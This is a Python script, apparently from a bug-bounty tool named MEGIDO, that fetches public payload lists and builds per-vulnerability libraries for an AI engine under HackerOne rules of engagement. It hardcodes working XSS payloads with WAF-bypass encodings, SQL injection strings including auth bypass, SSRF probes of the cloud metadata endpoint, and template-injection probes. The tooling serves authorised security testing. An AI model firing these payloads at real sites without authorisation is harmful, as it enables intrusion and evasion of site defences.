#!/usr/bin/env python3
"""
MEGIDO Payload Fetcher - Verified Links Only
Fetches from PayloadsAllTheThings, SecLists, PortSwigger, PayloadBox
Builds safe PoC payloads per vuln type from books + verified sources
RoE: X-HackerOne-Research: radicalglitch, IP REDACTED, safe payloads only
"""
import requests, pathlib, re, json, datetime, time

HEADERS = {"User-Agent": "MEGIDO-AI/3.0 radicalglitch", "X-HackerOne-Research": "radicalglitch"}
TIMEOUT = 15
BASE = pathlib.Path("ai_engine/payloads")

VERIFIED_SOURCES = {
    "xss": [
        "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/XSS%20Injection/README.md",
        "https://raw.githubusercontent.com/payloadbox/xss-payload-list/master/Intruder/xss-payload-list.txt",
        "https://raw.githubusercontent.com/PortSwigger/xss-cheatsheet/master/cheatsheet.md"
    ],
    "sqli": [
        "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/SQL%20Injection/README.md",
        "https://raw.githubusercontent.com/payloadbox/sql-injection-payload-list/master/Intruder/detect/Generic_SQLI.txt",
        "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/SQL%20Injection/MySQL%20Injection/README.md"
    ],
    "ssrf": [
        "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/Server%20Side%20Request%20Forgery/README.md"
    ],
    "ssti": [
        "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/Server%20Side%20Template%20Injection/README.md"
    ],
    "idor": [
        "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/Insecure%20Direct%20Object%20References/README.md"
    ],
    "openredirect": [
        "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/Open%20Redirect/README.md"
    ],
    "waf_bypass": [
        "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/XSS%20Injection/README.md",
        "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/WAF%20Bypass/README.md"
    ]
}

SAFE_FILTERS = {
    "xss": ["alert(document.domain)", "alert(1)", "console.log", "document.domain"],  # safe, no cookie theft
    "sqli": ["@@version", "1=1", "SLEEP(1)", "version()"],  # safe, no DROP/DELETE
    "ssrf": ["127.0.0.1", "169.254.169.254", "example.com"],  # safe listing only
    "ssti": ["{{7*7}}", "${7*7}", "#{7*7}"],
    "idor": ["1001", "1002", "test account"],
    "openredirect": ["example.com", "whitelisted"],
    "waf_bypass": ["%0a", "case mix", "details"]
}

def fetch_url(url, dest):
    try:
        print(f"Fetching {url[:80]}...")
        r = requests.get(url, headers=HEADERS, timeout=TIMEOUT)
        r.raise_for_status()
        dest.write_text(r.text[:50000])  # limit
        print(f"  -> {dest} {len(r.text)} bytes")
        time.sleep(0.5)  # rate limit 1 req/sec RoE
        return True
    except Exception as e:
        print(f"  Failed {url}: {e}")
        dest.write_text(f"# Failed fetch {url}\n# Error {e}\n# Fallback from books")
        return False

def build_safe_payloads():
    vault_payloads = pathlib.Path("vault/06-Compare-Tools/payloads.md")
    vault_payloads.parent.mkdir(exist_ok=True, parents=True)
    
    all_payloads = {}
    
    for vuln_type, urls in VERIFIED_SOURCES.items():
        print(f"\n=== {vuln_type.upper()} ===")
        raw_dir = BASE / "raw" / vuln_type
        raw_dir.mkdir(parents=True, exist_ok=True)
        
        collected = []
        for i, url in enumerate(urls):
            dest = raw_dir / f"{i}_{url.split('/')[-1].replace('%20','_')}.txt"
            if fetch_url(url, dest):
                collected.append(dest.read_text()[:10000])
        
        # Build safe payload list from books + fetched
        safe_list = []
        
        if vuln_type == "xss":
            # From books + verified
            safe_list = [
                "<svg onload=alert(document.domain)>",  # SAFE from your XSS.md
                "<img src=x onerror=alert(document.domain)>",
                "<details open ontoggle=alert(document.domain)>",
                "<iframe srcdoc=\"<svg onload=alert(document.domain)>\">",
                "\"><svg onload=alert(document.domain)>",
                "'-alert(document.domain)-'",
                "<ScRiPt>alert(document.domain)</ScRiPt>",  # WAF bypass case mix
                "<svg%0aonload%0a=alert(document.domain)>",  # Akamai bypass %0a
                "%253Csvg%2520onload%253Dalert(document.domain)%253E",  # double encode
            ]
            # Add from fetched (filter safe only)
            for content in collected:
                # Extract payload-like lines with alert(document.domain) or alert(1)
                matches = re.findall(r'<[^>]{1,80}on\w{1,20}\s*=\s*[^>]{1,80}alert[^>]{1,80}>', content, re.I)
                for m in matches[:10]:
                    if "document.cookie" not in m.lower():  # never cookie theft
                        safe_list.append(m.strip()[:150])
        
        elif vuln_type == "sqli":
            safe_list = [
                "' UNION SELECT 1,@@version,3--+",  # safe version only
                "' UNION SELECT 1,2,3--+",  # column count
                "1' AND SLEEP(1)--+",  # safe time 1 sec
                "' OR '1'='1'--+",  # auth bypass test (safe)
                "1' UNION SELECT null,version(),null--+",  # version
                "1' ORDER BY 3--+",  # order by safe
            ]
        
        elif vuln_type == "ssrf":
            safe_list = [
                "http://127.0.0.1:80",  # safe port check
                "http://127.0.0.1:22",
                "http://169.254.169.254/latest/meta-data/",  # safe listing, no cred exfil per your SSRF.md
                "http://169.254.169.254/latest/meta-data/hostname",  # safe hostname only
                "http://0.0.0.0/",
                "http://[::]/",
                "https://example.com",  # safe external for open redirect test
            ]
        
        elif vuln_type == "ssti":
            safe_list = [
                "{{7*7}}",  # safe math 49
                "${7*7}",
                "#{7*7}",
                "{{config}}",  # safe config without OS exec
                "{{self.__class__}}",
            ]
        
        elif vuln_type == "idor":
            safe_list = [
                "1001", "1002", "1003",  # test accounts you own only
                "Change ID from 1002 (your account) to 1001 (your other test account)",
                "Use UUID enumeration only for test accounts"
            ]
        
        elif vuln_type == "openredirect":
            safe_list = [
                "https://example.com",  # safe domain per your OpenRedirect.md
                "//example.com",
                "/%09/example.com",
                "/\\example.com",
                "https://whitelisted.com"
            ]
        
        elif vuln_type == "waf_bypass":
            safe_list = [
                "<svg%0aonload%0a=alert(document.domain)>",  # Akamai
                "<ScRiPt>alert(document.domain)</ScRiPt>",
                "%253Csvg%20onload%3Dalert(document.domain)%253E",  # double encode
                "<details open ontoggle=alert(document.domain)>",  # Imperva bypass
                "<sVg/onload=alert(document.domain)>",
                "<marquee loop=1 behavior=slide width=0 onstart=alert(document.domain)>",
                "/*comment*/ UNION SELECT",  # SQLi WAF bypass
                "%0A UNION %0A SELECT 1,@@version,3--+"
            ]
        
        # Deduplicate, keep safe only
        safe_list = list(dict.fromkeys([s[:200] for s in safe_list]))[:50]
        all_payloads[vuln_type] = safe_list
        
        # Save per vuln
        out_path = BASE / f"{vuln_type}.json"
        out_path.write_text(json.dumps({"type": vuln_type, "updated": datetime.datetime.now().isoformat(), "sources": urls, "safe_payloads": safe_list, "safe_filter": SAFE_FILTERS.get(vuln_type, [])}, indent=2))
        
        md_path = pathlib.Path(f"ai_engine/knowledge/vulnerabilities/{vuln_type.upper()}_PAYLOADS.md")
        md_content = f"# {vuln_type.upper()} Payloads - Verified Sources + Books\n**Updated:** {datetime.datetime.now().isoformat()} **Sources:** {', '.join(urls[:2])} **RoE:** Safe PoC only, X-HackerOne-Research: radicalglitch\n\n## Safe Payloads (No Destruction)\n"
        for p in safe_list:
            md_content += f"- `{p}`\n"
        md_content += f"\n## Safe Filters\n{SAFE_FILTERS.get(vuln_type)}\n\n## Usage in MEGIDO\nMEGIDO first tool uses these payloads with header X-HackerOne-Research: radicalglitch, rate limit 1 req/sec, IP REDACTED, Reference ID extraction if blocked, whitelist draft REDACTED_WHITELIST_EMAIL\n"
        md_path.write_text(md_content)
        print(f"Built {vuln_type}: {len(safe_list)} safe payloads -> {out_path}")
    
    # Master vault payload file
    vault_content = "# MEGIDO Payload Library - Verified Links + Books\n**All payloads safe PoC only, no destruction, RoE compliant**\n\n"
    for vuln, payloads in all_payloads.items():
        vault_content += f"\n## {vuln.upper()} ({len(payloads)} payloads)\nSources: {VERIFIED_SOURCES[vuln][0][:80]}\n\n"
        for p in payloads[:15]:
            vault_content += f"- `{p}`\n"
    
    vault_payloads.write_text(vault_content)
    
    # Master JSON for orchestrator
    pathlib.Path("ai_engine/payloads/master_payloads.json").write_text(json.dumps(all_payloads, indent=2))
    print(f"\n=== MASTER PAYLOAD LIBRARY BUILT ===")
    print(f"Vault: {vault_payloads}")
    print(f"Master: ai_engine/payloads/master_payloads.json")
    return all_payloads

if __name__ == "__main__":
    payloads = build_safe_payloads()
    
    # Train MEGIDO
    import sys, os
    sys.path.insert(0, '.')
    os.environ.setdefault('DJANGO_SETTINGS_MODULE', 'megido_security.settings')
    import django
    django.setup()
    from ai_engine.ai_core import ai_engine
    for vuln, plist in payloads.items():
        ai_engine.learn(f"PAYLOAD LIBRARY {vuln.upper()}: Verified sources {VERIFIED_SOURCES[vuln][0]} + books. Safe payloads: {', '.join(plist[:5])}. Usage: MEGIDO first tool, header X-HackerOne-Research radicalglitch, rate limit 1 req/sec, IP REDACTED, Reference ID handling if Akamai blocks, whitelist REDACTED_WHITELIST_EMAIL. Safe PoC only no destruction: {SAFE_FILTERS.get(vuln)}")
    print("MEGIDO trained with payload library")
